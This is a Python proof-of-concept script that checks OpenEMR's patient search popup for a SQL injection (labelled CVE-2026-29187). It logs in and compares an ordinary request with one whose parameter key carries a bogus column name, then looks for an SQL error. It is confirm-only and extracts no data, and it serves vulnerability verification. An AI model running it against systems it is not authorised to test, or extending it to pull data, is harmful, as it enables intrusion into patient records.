#!/usr/bin/env python3
"""
CVE-2026-29187 — OpenEMR Patient Search SQL injection via the parameter KEY.
Read/confirm-only, error-based (no data extraction).

new_search_popup.php uses a request parameter key of the form 'mf_<col>' as a column
identifier. A valid column (mf_fname) yields a normal response; a bogus column
(mf_<marker>) injected through the key produces an 'Unknown column' SQL error on the
vulnerable build. The 8.0.0.3 patch (c61887a) whitelists column names, so the error
disappears. The differential confirms the SQLi.

Interface matches run_poc.py. Exit 0 = SQLi confirmed, 2 = not confirmed, 3 = env error.
"""
import argparse, sys
import requests
requests.packages.urllib3.disable_warnings()


def login(s, base, user, pw, site):
    r = s.post(f"{base}/interface/main/main_screen.php?auth=login&site={site}",
               data={"new_login_session_management": "1", "authProvider": "Default",
                     "authUser": user, "clearPass": pw, "languageChoice": "1"},
               allow_redirects=False, timeout=30, verify=False)
    return r.status_code in (302, 303) and "token_main" in r.headers.get("Location", "")


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--user", default="admin")
    ap.add_argument("--password", default="")
    ap.add_argument("--site", default="default")
    ap.add_argument("--probe-file", default="amndrXcol")
    a = ap.parse_args()
    base = a.target.rstrip("/")
    marker = a.probe_file or "amndrXcol"
    s = requests.Session()

    if not login(s, base, a.user, a.password, a.site):
        print("[-] Authentication failed", file=sys.stderr)
        sys.exit(2)
    print(f"[+] Authenticated as {a.user}")
    ep = f"{base}/interface/new/new_search_popup.php"
    err = ("unknown column", "sql", "mysqli", "syntax")

    try:
        baseline = s.get(ep, params={"mf_fname": "a", "site": a.site}, timeout=30, verify=False).text
        injected = s.get(ep, params={f"mf_{marker}": "a", "site": a.site}, timeout=30, verify=False).text
    except requests.RequestException as e:
        print(f"[!] Connection error: {e}", file=sys.stderr)
        sys.exit(3)

    base_err = any(k in baseline.lower() for k in err)
    inj_err = any(k in injected.lower() for k in err)
    print(f"[*] baseline(mf_fname) sql_error={base_err}   injected(mf_{marker}) sql_error={inj_err}")

    if inj_err and not base_err:
        print(f"[+] CONFIRMED: SQL injection via parameter key — 'mf_{marker}' column "
              f"identifier reached the query (Unknown column SQL error); benign key did not.")
        sys.exit(0)
    print("[-] Not confirmed (no differential SQL error).")
    sys.exit(2)


if __name__ == "__main__":
    main()
